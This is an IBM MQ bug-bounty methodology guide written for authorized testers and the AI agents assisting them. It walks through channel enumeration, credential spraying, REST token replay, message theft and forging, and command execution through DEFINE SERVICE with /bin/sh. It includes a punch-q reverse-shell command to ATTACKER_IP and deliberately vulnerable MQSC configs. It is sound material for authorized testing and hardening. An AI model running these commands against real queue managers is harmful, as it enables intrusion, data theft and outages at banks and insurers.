---
technology: "IBM MQ"
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: messaging
version: "1.1"
source: "upstream-only; zero corpus evidence by design (owner-approved new-unit wave 2026-11-13) — MQSC/PCF/REST syntax and the CREATE_SERVICE warning verified against ibm.com/docs (9.2–9.4), mq-container developer-config, sensepost/punch-q README 2026-11-13 + rewritten from HackTricks (src/network-services-pentesting/1414-pentesting-ibmmq.md), CC BY-NC 4.0, accessed 2026-11-13; enrichment 2026-12-03 verified LtpaToken2 120-minute default, REST CSRF-header semantics, reason-code 2035/CHLAUTH RUNCHECK behavior, service-object identity inheritance, and the 2025–2026 CVE set against ibm.com/docs and IBM Security Bulletins (see References)"
provenance: "hybrid: corpus-grounded (1 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; FastAPI-standard expansion 2026-12-03 — added triage table, config VULNERABLE/SECURE pairs, noise/scope discipline, current-year CVE quick table (CVE-2026-10747/-10027 pre-auth RCE, CVE-2025-36128 Slowloris, CVE-2025-27365 channel-process UAF), and coverage-closeout + References trail; load-bearing claims re-grounded in IBM primary sources, credit in source line"
last-refresh: "2026-12-03"
---

# IBM MQ bug-bounty methodology

Companion overview: [[ibmmq]].

Scope: queue-manager and channel enumeration on 1414, the mqweb REST surface on 9443, CHLAUTH/OAM triage, message browse/put/dump, and administrative program-execution paths (service definition, triggering). Sibling brokers: [[activemq]], [[rabbitmq]].

Audience and rules of engagement: offensive operators and the AI agents assisting them, under written authorization. Every technique below is single-connection, low-volume, and evidence-oriented. IBM MQ is transaction infrastructure under banks and insurers — the destructive primitives here (bulk queue drains, service creation, administrative subscriptions, and a 2026 cluster of crash-on-malformed-message CVEs) will take production down if fired carelessly. Prefer the non-destructive form of every check; gate every state change on explicit approval and record-restore.

## Where the money is (triage priority)

Work top-down on a fresh target. The payout ladder for IBM MQ is not memory-corruption — it is *reaching an identity that reaches queue-manager authority*, because that authority includes running local programs by design.

| Priority | Class | Typical MQ shape | Severity |
|---|---|---|---|
| 1 | Pre-auth listener RCE (unpatched build) | 1414 reachable, build below the CVE-2026-10747 / CVE-2026-10027 fix floor — exploited *before* authentication | Critical |
| 2 | Privileged channel mapping → program execution | `SVRCONN` with `MCAUSER('mqm')` or a CHLAUTH `USERSRC(CHANNEL)`/mapping to an admin id, then `DEFINE SERVICE` / triggering | Critical |
| 3 | Default / unauthenticated channel | `DEV.ADMIN.SVRCONN`, `SYSTEM.DEF.SVRCONN`, `SYSTEM.AUTO.SVRCONN` accepting no app credentials | High–Critical |
| 4 | Console/REST token or credential reuse (9443) | `MQWebAdmin` login, stolen `LtpaToken2` cookie, reused service-account password → admin MQSC over REST | High–Critical |
| 5 | CHLAUTH disabled / backstop removed | `ALTER QMGR CHLAUTH(DISABLED)`, or `SET CHLAUTH(*) TYPE(BLOCKUSER)` not blocking `*MQADMIN` | High |
| 6 | Message tampering / theft | browse, destructive get, forged put, topic publish across 1414 and 9443 | Medium–High |
| 7 | QREMOTE / QALIAS pivot | local definition resolves to another qmgr or object the identity can't open directly | Medium–High |
| 8 | Artifact-leaked topology | CCDT (`AMQCLCHL.TAB`/JSON/`MQCCDTURL=`), `mqclient.ini`, `.kdb`/`.sth`/`.p12` in app servers, CI, K8s secrets | Medium |
| 9 | REST/Console DoS exposure (9443) | Slowloris per CVE-2025-36128 on an un-fronted Liberty | Low–Medium |
| 10 | Info disclosure | qmgr/channel names, cipher posture, verbose errors from an over-sharing listener | Low–Info |

Phases 0–1 build the target map; 2–3 decide which identity you hold and what it maps to; 4–6 are where payouts land. Priority 1 is a version-and-patch check you can often close without sending a single malformed byte — do not weaponize the overflow against production (see Noise and scope discipline).

## Phase 0 — Tooling

**punch-q** (SensePost; Python on pymqi, dockerized): message get/put/sniff, command execution via MQ services, credential brute modes. `docker run --rm -ti leonjza/punch-q`. **pymqi** (pip) for custom PCF; needs IBM MQ client libraries on the library path (`export LD_LIBRARY_PATH=/opt/mqm/lib64` with the redistributable client extracted there). Prefer a current redistributable client for new labs; the archived 9.0.0.4 RPM recipe (accept license, `rpm --prefix /opt/mqm -ivh --nodeps --force-debian ...`, strip the platform check in `mqlicense.sh` only in a disposable lab) is legacy, kept only to reproduce old tooling.

Preconditions before you touch the target: confirm 1414/9443 are in scope and in the authorized window; note the program's stance on DoS and state change; stand up the Phase 7 lab first so every command below is one you have already run against a box you own. Record the client build you connect with — some findings (and some crashes) are build-specific on *both* ends.

## Phase 1 — Enumeration on 1414

**Precondition:** TCP reach to the listener. **Evidence to open the phase:** a `nc`/`curl -v` banner or a punch-q connection log proving the port speaks MQ, plus the timestamp — your first observation of the surface.

Before authenticating, settle the Priority-1 question: **what build is this, and is it patched?** A pre-auth heap overflow in protocol message processing (CVE-2026-10747, CVSS 10; the compressed-channel sibling CVE-2026-10027) is reachable *before* any credential. Build level is reliably readable only post-auth (`DISPLAY QMGR VERSION CMDLEVEL`, below) or from client artifacts/patch records; when you cannot determine it, say so and treat an unpatched-looking estate as the top risk in the report rather than firing the overflow (Noise and scope discipline).

Queue-manager name (often unprotected):

```bash
docker run --rm -ti leonjza/punch-q --host 198.51.100.10 --port 1414 discover name
# Queue Manager name: MYQUEUEMGR
```

Channels (internal wordlist; developer images ship channels that accept no application credentials — try omitting `--username/--password` first):

```bash
docker run --rm -ti leonjza/punch-q --host 198.51.100.10 --port 1414 discover channels
# "DEV.ADMIN.SVRCONN" exists and was authorised.
# "SYSTEM.AUTO.SVRCONN" might exist, but user was not authorised.
```

**Decision point** on the discover output: *authorised* with no credentials supplied → you hold an identity already; jump to Phase 3 (what does it map to?) and Phase 6 (can it reach program execution?). *Exists but not authorised* → Phase 3 CHLAUTH/OAM triage to learn why. *TLS error rather than reason `2035`* → the channel wants `SSLCIPH` and possibly a client certificate; pivot to artifact looting below rather than spraying.

One working channel enumerates the rest — punch-q's `show channels -p '*'` (name, type, MCA user, conn name, SSL cipher) or pymqi PCF:

```python
import pymqi
qmgr = pymqi.connect('MYQUEUEMGR', 'DEV.ADMIN.SVRCONN', '198.51.100.10(1414)', 'admin', '<PASSWORD>')
pcf = pymqi.PCFExecute(qmgr)
for rec in pcf.MQCMD_INQUIRE_CHANNEL({pymqi.CMQCFC.MQCACH_CHANNEL_NAME: '*'}):
    print(rec[pymqi.CMQCFC.MQCACH_CHANNEL_NAME])
```

The single most useful post-auth fact is the build level — it closes the Priority-1 question and gates the whole CVE table:

```bash
echo "DISPLAY QMGR VERSION CMDLEVEL" | runmqsc MYQUEUEMGR   # or the PCF/REST equivalent
# VERSION(09040000)  CMDLEVEL(940)   -> 9.4.0.0, below the 9.4.0.26 fix floor for CVE-2026-10747
```

Queues similarly: `show queues -p '*'` (created, name, type, depth) or pymqi's inquire-queue pattern. A non-empty **SSL Cipher** column (or punch-q reporting the channel "wants SSL") means shift from spraying to artifact looting: hunt `AMQCLCHL.TAB`/JSON CCDTs (including `MQCCDTURL=https://...` — HTTPS-hosted CCDTs leak qmgr names, channels, hosts, ports, TLS needs without touching the server), `mqclient.ini`, `*.kdb`, `*.sth`, `*.p12` in app servers, CI jobs, containers, Kubernetes secrets.

Users / spraying: `punch-q discover users --channel DEV.ADMIN.SVRCONN` tests candidate credentials against a channel. MQ validates identities against the local OS or LDAP — include approved OS/directory/service-account candidates, do not assume reuse, and respect lockout policy. A TLS error instead of reason `2035` suggests the channel exists but wants `SSLCIPH` and possibly client certs; corroborate (gateways normalize errors).

**Evidence to capture for Phase 1:** qmgr name; the channel table with the MCAUSER and SSLCIPH columns verbatim; the build level; and, for any channel that authorised without credentials, the exact connection string that worked. These are the facts a triager reproduces.

## Phase 2 — mqweb on 9443

**Precondition:** HTTPS reach to 9443 with `mqweb` enabled. This surface is frequently reachable from jump hosts, VPN, and ingress even when 1414 is ACLed to app subnets — enumerate it independently. Console: `https://TARGET:9443/ibmmq/console`. Two APIs, different roles:

- **Administrative REST** (`MQWebAdmin`/`MQWebAdminRO`): executes MQSC remotely.
- **Messaging REST** (`MQWebUser` + OAM on the object): browse/put/delete messages. A dead `/admin/` does not imply `/messaging/` is absent (stand-alone web servers from 9.4.0 front remote qmgrs with messaging only).

```bash
# MQSC over the admin REST endpoint
curl -sku 'admin:<PASSWORD>' -H 'ibm-mq-rest-csrf-token: x' -H 'Content-Type: text/plain;charset=utf-8' \
  --data 'DISPLAY QMGR ALL' \
  https://198.51.100.10:9443/ibmmq/rest/v3/admin/action/qmgr/MYQUEUEMGR/mqsc
```

The `ibm-mq-rest-csrf-token` header is required on every POST/PATCH/DELETE; from 9.0.5 onward **its value may be anything, including blank** — it is a header-presence check, not a secret, so `x` suffices. That is itself worth noting: the CSRF control is defeated by any client that can set a header, so the real protection is the credential/cookie, not the token.

Token deployments: `POST /ibmmq/rest/v3/login` returns an **LtpaToken2** cookie replayable for both APIs until expiry (**120 minutes by default**, shared between the REST API and the Console when both use token auth) — a stolen cookie jar is both message access and admin. The cookie name carries a per-restart random suffix (`LtpaToken2<suffix>`); match on the prefix when scraping a jar.

```bash
# Login once, reuse the cookie jar for admin + messaging until it expires
curl -skc jar.txt -X POST https://198.51.100.10:9443/ibmmq/rest/v3/login \
  -H 'Content-Type: application/json' -H 'ibm-mq-rest-csrf-token: x' \
  --data '{"username":"admin","password":"<PASSWORD>"}'
curl -skb jar.txt -H 'ibm-mq-rest-csrf-token: x' \
  https://198.51.100.10:9443/ibmmq/rest/v3/admin/qmgr
```

**Decision point:** admin login succeeds → you have full MQSC; proceed to Phases 3–6 over REST without ever touching 1414. Only messaging works → you are an `MQWebUser`; Phase 5 message operations are your surface, and the admin REST roles are a privilege-escalation target (credential reuse, a second account, an LtpaToken2 lifted from a browser). **Evidence:** the login response, the role you resolved (which endpoints answered 200 vs 403), and the cookie's observed lifetime if you tested expiry.

## Phase 3 — CHLAUTH / OAM triage

"It connects but returns 2035" is a rule/permission wall, not a bad password — reason `2035` (`MQRC_NOT_AUTHORIZED`) fires when CHLAUTH blocks the inbound mapping or OAM denies the object operation. Find the firing rule (needs admin MQSC locally or via 9443):

```bash
echo "DISPLAY CHLAUTH(DEV.ADMIN.SVRCONN) MATCH(RUNCHECK) CLNTUSER('app') ADDRESS('198.51.100.99')" \
  | runmqsc MYQUEUEMGR
```

`MATCH(RUNCHECK)` simulates one connection and returns the single record that would fire for that address and CLNTUSER — the authoritative "why". Constraints to respect: parameters must be non-generic, and `ADDRESS` must be a literal IP, not a hostname. Over PCF, `MQCMD_INQUIRE_CHLAUTH_RECS` returns the records and their MCAUSER mappings — confirm whether the channel maps remote users to a privileged local account before trying object access.

### Code pair — channel mapping (the Priority-2 failure)

```mqsc
# VULNERABLE — every inbound connection runs as the privileged mqm identity
DEFINE CHANNEL(DEV.ADMIN.SVRCONN) CHLTYPE(SVRCONN) MCAUSER('mqm')
SET CHLAUTH(DEV.ADMIN.SVRCONN) TYPE(ADDRESSMAP) ADDRESS('*') USERSRC(CHANNEL)
# anyone who reaches the channel holds queue-manager administration -> program execution

# SECURE — block privileged ids as a backstop, map an authenticated DN to a low-rights app id
ALTER QMGR CHLAUTH(ENABLED) CONNAUTH(SYSTEM.DEFAULT.AUTHINFO.IDPWOS)
SET CHLAUTH(*) TYPE(BLOCKUSER) USERLIST('*MQADMIN')
SET CHLAUTH(DEV.APP.SVRCONN) TYPE(SSLPEERMAP) SSLPEER('CN=appclient') USERSRC(MAP) MCAUSER('app')
```

Test for the vulnerable shape with `DISPLAY CHANNEL(*) MCAUSER` and the RUNCHECK above: an `MCAUSER` of `mqm`/`*MQADMIN`, `USERSRC(CHANNEL)` on a reachable channel, or a `BLOCKUSER` list that omits `*MQADMIN`, each means your mapped identity may already be administrative. The backstop itself can be switched off wholesale:

```mqsc
# VULNERABLE — pre-7.1 behavior restored; no channel-level address/user filtering at all
ALTER QMGR CHLAUTH(DISABLED)

# SECURE
ALTER QMGR CHLAUTH(ENABLED)
```

Effective authorities, three equivalent views: `DISPLAY AUTHREC` (MQSC), `dspmqaut` (host shell), `MQCMD_INQUIRE_ENTITY_AUTH` (PCF). The two rows that gate remote PCF admin:

```bash
echo "DISPLAY AUTHREC PROFILE(SYSTEM.ADMIN.COMMAND.QUEUE) OBJTYPE(QUEUE) PRINCIPAL('app')" | runmqsc MYQUEUEMGR
echo "DISPLAY AUTHREC PROFILE(SYSTEM.DEFAULT.MODEL.QUEUE) OBJTYPE(QUEUE) PRINCIPAL('app')" | runmqsc MYQUEUEMGR
# host shell: dspmqaut -m MYQUEUEMGR -t queue -n SYSTEM.ADMIN.COMMAND.QUEUE -p app
```

**Decision point:** PCF administration needs only two system objects — `PUT`/`INQ` on `SYSTEM.ADMIN.COMMAND.QUEUE` and `DSP` on `SYSTEM.DEFAULT.MODEL.QUEUE` (for the dynamic reply queue). If your principal holds those, you can issue any `MQCMD_*` the OAM allows — including the Phase 6 program-execution commands — without a single extra privilege. **Evidence:** the RUNCHECK record naming the firing rule, the resolved MCAUSER for your identity, and the AUTHREC/`dspmqaut` rows for those two system queues.

## Phase 4 — Topics / pub-sub recon (state-changing — authorized labs)

```bash
echo "DISPLAY TOPIC(*) TOPICSTR" | runmqsc MYQUEUEMGR
echo "DISPLAY SUB(*) ALL"       | runmqsc MYQUEUEMGR
```

With admin rights, an administrative subscription routes a whole topic tree into a queue you control (`DEFINE QLOCAL(...)` + `DEFINE SUB(...) TOPICSTR('dev/#') DEST(...) DESTCLAS(PROVIDED)`); this changes qmgr state and can capture production traffic — record, approve, restore. App-level `pub`/`sub` rights alone do not grant administrative subscription creation.

**Gate:** creating a subscription is state-changing and, on a busy topic, a live-data interception — it needs explicit written approval, a named capture queue you own, and a restore step (`DELETE SUB`, `DELETE QLOCAL`). **Evidence:** the `DISPLAY SUB` before/after, the capture-queue depth you produced, and the deletion confirming restore. A single demonstrative message is sufficient proof; do not leave a subscription draining a production tree.

## Phase 5 — Message operations

Non-destructive first, per in-scope queue. Browse and sniff read without consuming; `get`/`dump`/`DELETE` consume and are irreversible on a queue with no backup:

```bash
docker run --rm -ti leonjza/punch-q --host 198.51.100.10 --port 1414 --username admin --password '<PASSWORD>' \
  --channel DEV.ADMIN.SVRCONN messages sniff    # watch without consuming
# messages dump   — destructive bulk read; avoid on production queues
```

Through 9443 when 1414 is blocked (browse / destructive get / forged put / topic publish):

```bash
curl -sku 'app:<PASSWORD>' https://198.51.100.10:9443/ibmmq/rest/v3/messaging/qmgr/MYQUEUEMGR/queue/DEV.QUEUE.1/message
curl -sku 'app:<PASSWORD>' -X DELETE -H 'ibm-mq-rest-csrf-token: x' \
  https://198.51.100.10:9443/ibmmq/rest/v3/messaging/qmgr/MYQUEUEMGR/queue/DEV.QUEUE.1/message
curl -sku 'app:<PASSWORD>' -X POST -H 'ibm-mq-rest-csrf-token: x' -H 'Content-Type: text/plain;charset=utf-8' \
  --data 'tamper-test' \
  https://198.51.100.10:9443/ibmmq/rest/v3/messaging/qmgr/MYQUEUEMGR/queue/DEV.QUEUE.1/message
```

Note that the messaging `GET` endpoint is itself a *destructive get* by default on IBM MQ — it removes the message. Use the browse semantics (or confirm the endpoint's behavior in the lab first) before pointing it at a queue whose contents matter; a careless "read" is a data-loss event on a work queue.

**Pivot through QREMOTE:** an accessible remote-queue definition is a local name for another queue manager; `DISPLAY QREMOTE(*) RNAME RQMNAME XMITQ PUT` maps the route, a put to the local definition rides it. Local OAM checks the definition, not the resolved destination; `PUTAUT(DEF)` vs `PUTAUT(CTX)` changes who the far end sees — a successful local put does not prove remote delivery (confirm via marker, DLQ, or owner). Unrestricted `QALIAS` creation can similarly front objects the identity cannot open directly.

### Code pair — put authority context

```mqsc
# VULNERABLE — the far end trusts whatever identity the sending channel asserts
DEFINE CHANNEL(TO.BANK) CHLTYPE(SDR) XMITQ(BANK.XMIT) PUTAUT(CTX)   # on a channel you influence
# a forged message context rides the route and is actioned as a privileged user downstream

# SECURE — the receiver authorizes puts against the channel's own MCAUSER, not the message context
DEFINE CHANNEL(TO.BANK) CHLTYPE(RCVR) PUTAUT(DEF) MCAUSER('mqlink')
```

**Evidence for message ops:** the minimum proof, never the dataset. For BOLA-style cross-access, one record ID or header that proves you reached data you should not; for a forged put, a single tagged marker message and the downstream confirmation (DLQ entry, owner acknowledgement). Redact message bodies; never drain a queue to prove you can read it, and restore any message you consumed if the program rules require it.

## Phase 6 — Program execution (admin paths)

**A. Service definition.** `MQCMD_CREATE_SERVICE` / `DEFINE SERVICE` takes a `StartCommand` pointing at a local program. IBM MQ services are **always started under the user ID that started the queue manager** and inherit its environment and security — so a `SERVTYPE(COMMAND)` service whose `STARTCMD` is `/bin/sh` runs your command with queue-manager (typically `mqm`) authority. This is documented administrative behavior, not a memory bug: the entire engagement up to here has been a search for an identity that can reach this command. Via punch-q:

```bash
docker run --rm -ti leonjza/punch-q --host 198.51.100.10 --port 1414 --username admin --password '<PASSWORD>' \
  --channel DEV.ADMIN.SVRCONN command execute --cmd "/bin/sh" --args "-c id"
docker run --rm -ti leonjza/punch-q ... command reverse -i ATTACKER_IP -p 4444   # packaged bash/perl shells
```

Launch is asynchronous — verify via an approved side channel (lab marker file, logs, controlled callback). Via REST MQSC the same primitives are `DEFINE SERVICE(POC) CONTROL(MANUAL) SERVTYPE(COMMAND) STARTCMD('/bin/sh') STARTARG('-c id >/tmp/mq.id')`, then `START SERVICE(POC)`, then `DELETE SERVICE(POC)`.

**Gate and evidence:** code execution on production infrastructure is the most sensitive action in this document. Confirm the program explicitly permits it; prefer a non-destructive proof (`id`, `hostname`, or a write to a unique marker path you then read back) over any payload that changes system state; take the reply-queue output or marker file as evidence; then **clean up** — `DELETE SERVICE(POC)`, remove the marker, confirm no service object remains (`DISPLAY SERVICE(POC)` → not found). A reverse shell against production without specific authorization is out of scope regardless of how easy it is.

```mqsc
# VULNERABLE — an application identity holds +crt on the qmgr and can reach the command queue,
# so it can define and start a COMMAND service
SET AUTHREC OBJTYPE(QMGR) PRINCIPAL('app') AUTHADD(CRT,ALLADM)

# SECURE — service/command authority withheld from application identities; least privilege
SET AUTHREC OBJTYPE(QMGR)                      PRINCIPAL('app') AUTHRMV(CRT,ALLADM)
SET AUTHREC PROFILE(SYSTEM.ADMIN.COMMAND.QUEUE) OBJTYPE(QUEUE) PRINCIPAL('app') AUTHRMV(PUT)
```

**B. Triggering.** Where a trigger monitor already serves a queue's `INITQ`, swap the queue's `PROCESS` for one you define (`DEFINE PROCESS(...) APPLTYPE(UNIX) APPLICID('/bin/sh') USERDATA(...)`, `ALTER QLOCAL(APP.INPUT) PROCESS(...) TRIGGER TRIGTYPE(FIRST)`) and put one message to fire it; the triggered app runs as the trigger monitor's/queue manager's user. Recon first with `DISPLAY QLOCAL(*) INITQ PROCESS TRIGGER TRIGTYPE` and `DISPLAY PROCESS(*) APPLICID APPLTYPE USERDATA`. State-changing: record originals, restore.

**Custom PCF** for anything punch-q lacks — constants in `pymqi.CMQCFC` or raw numerics from IBM docs (e.g. `MQCMD_REFRESH_CLUSTER`, decimal 73, parameter `MQCA_CLUSTER_NAME` decimal 2029):

```python
response = pcf.MQCMD_REFRESH_CLUSTER({2029: "*"})
```

## Phase 7 — Lab

```bash
docker pull icr.io/ibm-messaging/mq:latest
docker run -e LICENSE=accept -e MQ_QMGR_NAME=MYQUEUEMGR -p1414:1414 -p9157:9157 -p9443:9443 --name testing-ibmmq icr.io/ibm-messaging/mq:latest
```

Default developer config: `DEV.ADMIN.SVRCONN` (admin only) / `DEV.APP.SVRCONN` (app), `DEV.BASE.TOPIC` = `dev/`, app gets put/get/browse/inq/pub/sub on `DEV.*`. From 9.4.0 the users exist only if their passwords are injected (`mqAdminPassword`/`mqAppPassword` secrets; the `MQ_ADMIN_PASSWORD` env vars are deprecated). Run every destructive or state-changing command in this lab before the engagement so the expected output — and the restore step — is known in advance. The lab is also where you confirm, non-destructively, whether a given build is below a CVE fix floor, rather than probing production.

## Noise and scope discipline (what NOT to do at volume)

IBM MQ sits under money movement; the fastest way to lose an engagement is a crash or a drained queue. Hold to single-connection, low-volume, reversible actions:

- **Do not weaponize the 2026 overflow CVEs against production.** CVE-2026-10747/-10027 and the authenticated distribution-list/MQINQ/XA overflows (CVE-2026-10575/-11381/-11378/-11375/-11725) are *crash-first* bugs — a malformed message can drop the queue manager and every connected application with it. Demonstrate exposure by **build level and patch state**, not by firing the payload. If the program demands a live PoC, do it in the lab against the same build and report that, or get narrow written sign-off for a maintenance window.
- **No credential floods.** Spraying trips MQ/LDAP/OS lockout and locks out real service accounts (an availability incident). Test a small, approved candidate set and respect lockout thresholds; a single `2035` tells you the wall exists.
- **No bulk `messages dump` / destructive get on production queues.** Draining a work queue loses in-flight business transactions. Browse/sniff first; consume only one message as proof, and restore it if required.
- **No Slowloris / connection-exhaustion at the 9443 Liberty surface.** CVE-2025-36128 is real, but demonstrating it is a DoS; report the missing load-balancer front and the version, not a live flood.
- **Service objects and administrative subscriptions are always gated.** Create → prove → delete, with the restore confirmed. Never leave a `SERVICE`, `SUB`, `PROCESS`, or `QLOCAL` you defined in place.
- **One qmgr, one window.** Cluster-wide commands (`MQCMD_REFRESH_CLUSTER`, cluster resets) ripple to every member — scope them explicitly or skip them.

## Known CVE quick table (verified)

Weighted to current-year advisories that define a live technique. The 2026 cluster is the headline: an unpatched listener is pre-auth RCE, and an authenticated connection is a crash hazard — both are reasons to establish build level in Phase 1 and to *not* fire overflows at production.

| Component | CVE | Problem (operator view) | Fixed |
|---|---|---|---|
| IBM MQ Server (listener, 1414) | CVE-2026-10747 (CVSS 10) | Heap buffer overflow in protocol message processing **before authentication** — unauthenticated remote DoS or code execution on the queue manager; the single most important build check | 9.1.0.38 / 9.2.0.44 / 9.3.0.42 / 9.4.0.26; CD → 10.0.0.5 |
| IBM MQ queue manager | CVE-2026-10027 | Buffer overflow in **compressed-channel** data processing; IBM frames it as unauthenticated RCE (container-image bulletin scores it PR:L — verify the prerequisites against the exact advisory for your deployment) | 9.1.0.38 / 9.2.0.44 / 9.3.0.42 LTS; see advisory for 9.4 / container |
| IBM MQ queue manager | CVE-2026-10575 / -11381 / -11378 | Heap/integer overflows in MQPUT distribution-header and distribution-list processing; **authenticated** — a malformed put crashes the qmgr (possible priv-esc/RCE per third-party DBs). Crash-first: do not fire at production | per IBM advisory; apply current CSU |
| IBM MQ queue manager | CVE-2026-11375 / -11725 | Overflows in XA transaction-identifier handling and MQINQ request processing; authenticated crash hazard | per IBM advisory; apply current CSU |
| IBM MQ REST API / Console (9443) | CVE-2025-36128 (CVSS 7.5) | Slowloris-class DoS: per-read timeouts not enforced on the Liberty web surface; unauthenticated. Remediation is a load balancer in front — report the exposure, do not flood | front with LB; apply CSU |
| IBM MQ channel process | CVE-2025-27365 (CVSS 6.5) | Use-after-free in the AMQRMPPA channel process: a crafted client connection crashes the channel agent (DoS) | 9.4.0.11 LTS / 9.4.2.1 CD |
| IBM MQ (local MQSC) | CVE-2015-7473 | One line of context: historical improper access control on some local MQSC commands — long fixed; cited only to note MQSC command security has a CVE history | superseded |

Third-party vulnerability databases (SentinelOne, Armis) and IBM's own bulletins occasionally disagree on severity and on authenticated-vs-unauthenticated for the 2026 cluster — gate on the IBM Security Bulletin for the specific deployment (server vs appliance vs container image), which is authoritative. Audit the *deployed* build (`DISPLAY QMGR VERSION CMDLEVEL`, patch records, image tag), not a changelog.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. Record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The listener is exploitable before authentication | build level is at or above the CVE-2026-10747/-10027 fix floor (Phase 1) |
| A channel accepts a connection with no application credentials | every in-scope channel returns `2035` or a TLS/cert challenge without valid credentials (Phase 1) |
| My mapped identity resolves to a privileged (`mqm`/`*MQADMIN`) account | RUNCHECK shows a low-rights MCAUSER and BLOCKUSER covers `*MQADMIN` (Phase 3) |
| I can reach the two system queues that enable PCF admin | AUTHREC/`dspmqaut` deny `PUT`/`INQ` on `SYSTEM.ADMIN.COMMAND.QUEUE` or `DSP` on the model queue (Phase 3) |
| An identity I hold can define and start a COMMAND service | service/command authority is withheld; `DEFINE SERVICE` is denied (Phase 6) |
| The 9443 surface grants admin via reused credentials or a replayable token | admin REST returns 403; no LtpaToken2 reuse across sessions; credentials are not shared with OS/LDAP (Phase 2) |
| A local put rides a QREMOTE/QALIAS to an object or qmgr I cannot open directly | the resolved route is authorized at the destination, not just the local definition (Phase 5) |
| Client artifacts leak the topology | no reachable CCDT / `mqclient.ini` / key repository exposes qmgr names, channels, or TLS material (Phase 1) |

The claim you can rarely close from outside: whether the queue manager's data crosses an internal segment in the clear when TLS terminates at a gateway. Name it as a deployment property to verify with the customer, not a property of MQ you proved remotely.

## Appendix — tools in prose

punch-q and pymqi (PCF clients), runmqsc/dspmqaut (host-side MQSC and authority views), amqsputc with `MQSERVER`/`MQSAMP_USER_ID` (sample put client), curl (REST admin + messaging + login), docker/podman (lab).

## Reporting

Structure every finding impact-first, the same way each time:

1. **Title — impact first.** "Unauthenticated remote code execution on queue manager MYQUEUEMGR via default `DEV.ADMIN.SVRCONN` mapping to `mqm` + `DEFINE SERVICE`" beats "MQ misconfiguration".
2. **Preconditions.** Network reach, the identity you started from, nothing exotic.
3. **Steps / PoC.** Copy-pasteable `runmqsc`/`curl`/punch-q, one action per step, expected vs. actual, and the build level.
4. **Evidence.** Redacted reply-queue output, the RUNCHECK record, the marker file — never more data than the proof needs; cleanup confirmed.
5. **Remediation.** MQ-specific: the secure half of the relevant code pair (CHLAUTH `BLOCKUSER` + mapped low-rights MCAUSER, OAM least privilege on the two system queues, `CHLAUTH(ENABLED)`, TLS with SSLPEER mapping, and the CVE fix floor from Phase 1).

Severity rules of thumb: pre-auth listener RCE or a default channel mapping to `mqm` — Critical; admin via reused credential/token on 9443 — High–Critical; cross-queue message read/tamper — Medium–High; DoS exposure (Slowloris, crash CVEs) reported as exposure not demonstrated — Low–Medium.

## References

- IBM Security Bulletin — IBM MQ unauthenticated remote code execution (CVE-2026-10747), CVSS 10, pre-auth heap overflow; fixes 9.1.0.38/9.2.0.44/9.3.0.42/9.4.0.26, CD→10.0.0.5; published 2026-09-14 — https://www.ibm.com/support/pages/security-bulletin-ibm-mq-vulnerable-unauthenticated-remote-code-execution-cve-2026-10747
- IBM Security Bulletin — IBM MQ queue manager unauthenticated RCE (CVE-2026-10027), compressed-channel buffer overflow — https://www.ibm.com/support/pages/security-bulletin-ibm-mq-queue-manager-vulnerable-unauthenticated-remote-code-execution-cve-2026-10027
- IBM Security Bulletin — Multiple vulnerabilities in IBM MQ Operator and queue manager container images (CVE-2026-10027 et al.) — https://www.ibm.com/support/pages/node/7289064
- IBM Security Bulletin — IBM MQ vulnerable to Slowloris DoS (CVE-2025-36128), REST API/Console, CVSS 7.5 — https://www.ibm.com/support/pages/security-bulletin-ibm-mq-vulnerable-slowloris-attack-which-type-denial-service-dos-cve-2025-36128
- NVD — CVE-2025-36128 detail — https://nvd.nist.gov/vuln/detail/CVE-2025-36128
- IBM Security Bulletin — IBM MQ denial of service, AMQRMPPA channel-process use-after-free (CVE-2025-27365); fix 9.4.0.11 LTS / 9.4.2.1 CD — https://www.ibm.com/support/pages/node/7232039
- SentinelOne vulnerability database — CVE-2026-10575 / -11381 / -11378 / -11375 / -11725 (third-party severity/preconditions; verify against IBM bulletins) — https://www.sentinelone.com/vulnerability-database/cve-2026-11378/
- IBM MQ docs — 2035 (07F3) (RC2035): MQRC_NOT_AUTHORIZED — https://www.ibm.com/docs/en/SSFKSJ_latest/reference/q041060_.html
- IBM MQ docs — DISPLAY CHLAUTH (MATCH(RUNCHECK) semantics, literal ADDRESS, non-generic parameters) — https://www.ibm.com/docs/en/SSFKSJ_9.2.0/com.ibm.mq.ref.adm.doc/q086070_.html
- IBM MQ docs — Working with services (services started under the queue manager's user ID; SERVTYPE COMMAND vs SERVER; CONTROL) — https://www.ibm.com/docs/en/SSFKSJ_9.2.0/com.ibm.mq.adm.doc/q020970_.html
- IBM MQ docs — Using token-based authentication with the REST API (LtpaToken2 default 120-minute expiry, shared with Console, randomized cookie name) — https://www.ibm.com/docs/SSFKSJ_9.2.0/com.ibm.mq.sec.doc/q128720_.htm
- IBM MQ docs — Using HTTP basic authentication with the REST API (ibm-mq-rest-csrf-token required on POST/PATCH/DELETE, value may be blank from 9.0.5) — https://ibm.com/docs/SSFKSJ_9.3.0/secure/q128710_.html
- IBM MQ docs — DELETE /messaging/qmgr/{qmgr}/queue/{queue}/message (destructive get semantics) — https://www.ibm.com/docs/SSFKSJ_9.2.0/com.ibm.mq.ref.dev.doc/q130930_.htm
- SensePost punch-q — https://github.com/sensepost/punch-q
- pymqi — https://github.com/dsuch/pymqi
- IBM mq-container (developer default config) — https://github.com/ibm-messaging/mq-container
